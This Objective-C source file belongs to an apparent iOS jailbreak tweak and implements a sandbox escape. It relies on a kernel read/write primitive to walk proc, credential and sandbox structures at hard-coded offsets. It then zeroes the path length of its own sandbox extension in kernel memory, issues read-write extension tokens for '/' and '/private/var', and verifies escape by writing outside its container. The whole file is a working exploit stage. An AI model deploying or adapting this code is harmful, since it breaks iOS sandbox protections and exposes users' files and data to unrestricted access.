// language: Objective-C, file: TCSandbox.m, target: iOS 27.0.1 arm64e
// KRW-only sandbox extension token issuance (ported from FilzaJailed27
// terminus/krw/sandbox_token.m). Sandbox kext layout on 27.0-27.2.1:
//   sandbox + 0x10              extension set
//   set + 8 * (0..8)            class buckets (djb2(class) % 9)
//   class node { next, extension list, class name }
//   extension  +0x00 next, +0x36 type (0 file), +0x40 path, +0x48 length
#import "TCSandbox.h"
#import "TCKernel.h"
#import "TCProcess.h"
#import "TCWatcher.h"

#import <dirent.h>
#import <dlfcn.h>
#import <errno.h>
#import <fcntl.h>
#import <limits.h>
#import <stdlib.h>
#import <string.h>
#import <unistd.h>

typedef char *(*TCSbxIssueFn)(const char *, const char *, uint32_t);
typedef int64_t (*TCSbxConsumeFn)(const char *);
typedef int (*TCSbxReleaseFn)(int64_t);

static const char *const kTCSbxRWClass = "com.apple.app-sandbox.read-write";
static int64_t gTCSbxHandles[8];
static int gTCSbxHandleCount;

static uint64_t TCSbxNormalize(uint64_t raw) {
    if (!raw) return 0;
    uint64_t c42 = raw & 0x3ffffffffffULL;
    if (c42 & 0x20000000000ULL) c42 |= ~0x3ffffffffffULL;
    if (c42 >= 0xffff800000000000ULL && c42 != ~0ULL) return c42;
    uint64_t c47 = raw & 0x7fffffffffffULL;
    if (c47 & 0x400000000000ULL) c47 |= ~0x7fffffffffffULL;
    if (c47 >= 0xffff800000000000ULL && c47 != ~0ULL) return c47;
    uint64_t v = raw & 0x00ffffffffffffffULL;
    if (v & 0x0000800000000000ULL) v |= 0xff00000000000000ULL;
    if (v >= 0xfffff00000000000ULL && v != ~0ULL) return v;
    return c42;
}

static BOOL TCSbxIsKernelPointer(uint64_t value) {
    return value >= 0xffff800000000000ULL && value != ~0ULL;
}

static BOOL TCSbxRead(TCKernel *kernel, uint64_t address, void *buffer,
                      size_t size) {
    if (!kernel.ready || !address || !buffer || !size) return NO;
    if ([kernel readAddress:address buffer:buffer size:size]) return YES;
    usleep(3000);
    return [kernel readAddress:address buffer:buffer size:size];
}

static BOOL TCSbxReadPtr(TCKernel *kernel, uint64_t address,
                         uint64_t *value) {
    uint64_t raw = 0;
    if (!TCSbxRead(kernel, address, &raw, sizeof(raw))) return NO;
    *value = TCSbxNormalize(raw);
    return YES;
}

static BOOL TCSbxFindExtension(TCKernel *kernel, uint64_t set,
                               const char *path, uint64_t *extensionOut) {
    const size_t wanted = strlen(path);
    for (unsigned bucket = 0; bucket < 9; ++bucket) {
        uint64_t node = 0;
        if (!TCSbxReadPtr(kernel, set + 8ULL * bucket, &node)) return NO;
        for (unsigned n = 0; node && n < 4096; ++n) {
            uint64_t extension = 0;
            if (!TCSbxReadPtr(kernel, node + 0x08, &extension)) return NO;
            for (unsigned e = 0; extension && e < 4096; ++e) {
                uint8_t type = 0xff;
                uint64_t fields[2] = {0, 0};
                if (!TCSbxRead(kernel, extension + 0x36, &type, 1) ||
                    !TCSbxRead(kernel, extension + 0x40, fields,
                               sizeof(fields))) {
                    return NO;
                }
                if (type == 0 && fields[1] == (uint64_t)wanted &&
                    wanted > 0 && wanted < PATH_MAX) {
                    char stored[PATH_MAX] = {0};
                    uint64_t storedPath = TCSbxNormalize(fields[0]);
                    if (TCSbxIsKernelPointer(storedPath) &&
                        TCSbxRead(kernel, storedPath, stored, wanted) &&
                        memcmp(stored, path, wanted) == 0) {
                        *extensionOut = extension;
                        TCTweakCoreWatcherLog([NSString stringWithFormat:
                            @"TCSBX extension 0x%llx bucket=%u len=%zu",
                            (unsigned long long)extension, bucket, wanted]);
                        return YES;
                    }
                }
                uint64_t next = 0;
                if (!TCSbxReadPtr(kernel, extension, &next)) return NO;
                extension = next;
            }
            uint64_t nextNode = 0;
            if (!TCSbxReadPtr(kernel, node, &nextNode)) return NO;
            node = nextNode;
        }
    }
    return NO;
}

BOOL TCSandboxGrantWideReadWrite(TCKernel *kernel) {
    if (!kernel.ready) return NO;
    TCSbxIssueFn issue =
        (TCSbxIssueFn)dlsym(RTLD_DEFAULT, "sandbox_extension_issue_file");
    TCSbxConsumeFn consume =
        (TCSbxConsumeFn)dlsym(RTLD_DEFAULT, "sandbox_extension_consume");
    TCSbxReleaseFn release =
        (TCSbxReleaseFn)dlsym(RTLD_DEFAULT, "sandbox_extension_release");
    if (!issue || !consume || !release) {
        void *lib = dlopen("/usr/lib/system/libsystem_sandbox.dylib",
                           RTLD_LAZY);
        if (lib) {
            if (!issue) issue = (TCSbxIssueFn)dlsym(
                lib, "sandbox_extension_issue_file");
            if (!consume) consume = (TCSbxConsumeFn)dlsym(
                lib, "sandbox_extension_consume");
            if (!release) release = (TCSbxReleaseFn)dlsym(
                lib, "sandbox_extension_release");
        }
    }
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"TCSBX spi issue=%d consume=%d release=%d",
        issue != NULL, consume != NULL, release != NULL]);
    if (!issue || !consume || !release) return NO;

    TCProcessInfo *selfInfo = [TCProcess.shared processForPID:getpid()];
    if (!selfInfo || !selfInfo.procAddress) {
        TCTweakCoreWatcherLog(@"TCSBX own proc missing");
        return NO;
    }

    char resolved[PATH_MAX] = {0};
    NSString *temporary = [NSTemporaryDirectory() stringByStandardizingPath];
    const char *own = realpath(temporary.fileSystemRepresentation, resolved);
    if (!own) own = temporary.fileSystemRepresentation;
    char ownPath[PATH_MAX] = {0};
    snprintf(ownPath, sizeof(ownPath), "%s", own);
    size_t ownLen = strlen(ownPath);
    while (ownLen > 1 && ownPath[ownLen - 1] == '/') ownPath[--ownLen] = 0;

    errno = 0;
    char *ownToken = issue(kTCSbxRWClass, ownPath, 0);
    int ownIssueErr = errno;
    errno = 0;
    int64_t handle = ownToken ? consume(ownToken) : -1;
    int ownConsumeErr = errno;
    free(ownToken);
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"TCSBX own path=%s token=%d handle=%lld issueErrno=%d consumeErrno=%d",
        ownPath, ownToken != NULL, handle, ownIssueErr, ownConsumeErr]);
    if (handle < 0) return NO;

    uint64_t procRO = 0, cred = 0, label = 0, sandbox = 0, set = 0;
    BOOL located =
        TCSbxReadPtr(kernel, selfInfo.procAddress + 0x18, &procRO) &&
        TCSbxReadPtr(kernel, procRO + 0x30, &cred) &&
        TCSbxReadPtr(kernel, cred + 0x78, &label) &&
        TCSbxReadPtr(kernel, label + 0x10, &sandbox) &&
        TCSbxReadPtr(kernel, sandbox + 0x10, &set);
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"TCSBX walk located=%d procRO=0x%llx cred=0x%llx label=0x%llx "
        @"sandbox=0x%llx set=0x%llx",
        located, (unsigned long long)procRO, (unsigned long long)cred,
        (unsigned long long)label, (unsigned long long)sandbox,
        (unsigned long long)set]);

    uint64_t extension = 0;
    BOOL patched = NO;
    if (located &&
        TCSbxFindExtension(kernel, set, ownPath, &extension)) {
        uint64_t zero = 0;
        for (int attempt = 0; attempt < 4 && !patched; ++attempt) {
            BOOL wrote = [kernel writeBuffer:extension + 0x48
                                       input:&zero size:8];
            uint64_t back = ~0ULL;
            BOOL readOK = TCSbxRead(kernel, extension + 0x48, &back, 8);
            TCTweakCoreWatcherLog([NSString stringWithFormat:
                @"TCSBX clearLength attempt=%d wrote=%d readOK=%d back=0x%llx",
                attempt + 1, wrote, readOK, (unsigned long long)back]);
            if (readOK && back == 0) patched = YES;
            else usleep(250000);
        }
    } else if (located) {
        TCTweakCoreWatcherLog(@"TCSBX own extension record not found");
    }

    NSMutableArray<NSString *> *issuedPaths = [NSMutableArray array];
    NSMutableArray<NSString *> *issuedTokens = [NSMutableArray array];
    NSArray<NSString *> *paths = @[@"/", @"/private/var"];
    if (patched) {
        for (NSString *path in paths) {
            errno = 0;
            char *token = issue(kTCSbxRWClass, path.fileSystemRepresentation,
                                0);
            int issueErr = errno;
            if (token) {
                [issuedPaths addObject:path];
                [issuedTokens addObject:[NSString stringWithUTF8String:token]
                    ?: @""];
                free(token);
                TCTweakCoreWatcherLog([NSString stringWithFormat:
                    @"TCSBX token issued for %@", path]);
            } else {
                TCTweakCoreWatcherLog([NSString stringWithFormat:
                    @"TCSBX token refused for %@ errno=%d", path, issueErr]);
            }
        }
    }

    errno = 0;
    int released = release(handle);
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"TCSBX own extension released=%d errno=%d",
        released == 0, errno]);

    BOOL anyConsumed = NO;
    for (NSUInteger i = 0; i < issuedTokens.count; ++i) {
        NSString *token = issuedTokens[i];
        errno = 0;
        int64_t consumed = consume(token.UTF8String);
        int consumeErr = errno;
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"TCSBX consume %@ handle=%lld errno=%d",
            issuedPaths[i], consumed, consumeErr]);
        if (consumed >= 0) {
            anyConsumed = YES;
            if (gTCSbxHandleCount < 8) {
                gTCSbxHandles[gTCSbxHandleCount++] = consumed;
            }
        }
    }

    errno = 0;
    int fd = open("/private/var/mobile/.hvrizxn_sbx_test",
                  O_WRONLY | O_CREAT | O_TRUNC, 0644);
    int openErr = errno;
    if (fd >= 0) {
        (void)write(fd, "ok", 2);
        close(fd);
        unlink("/private/var/mobile/.hvrizxn_sbx_test");
    }
    DIR *dir = opendir("/private/var/mobile/Library");
    unsigned entries = 0;
    if (dir) {
        while (readdir(dir)) ++entries;
        closedir(dir);
    }
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"TCSBX verify write=%d openErrno=%d dir=%d entries=%u patched=%d "
        @"consumed=%d",
        fd >= 0, openErr, dir != NULL, entries, patched, anyConsumed]);
    return patched && anyConsumed;
}
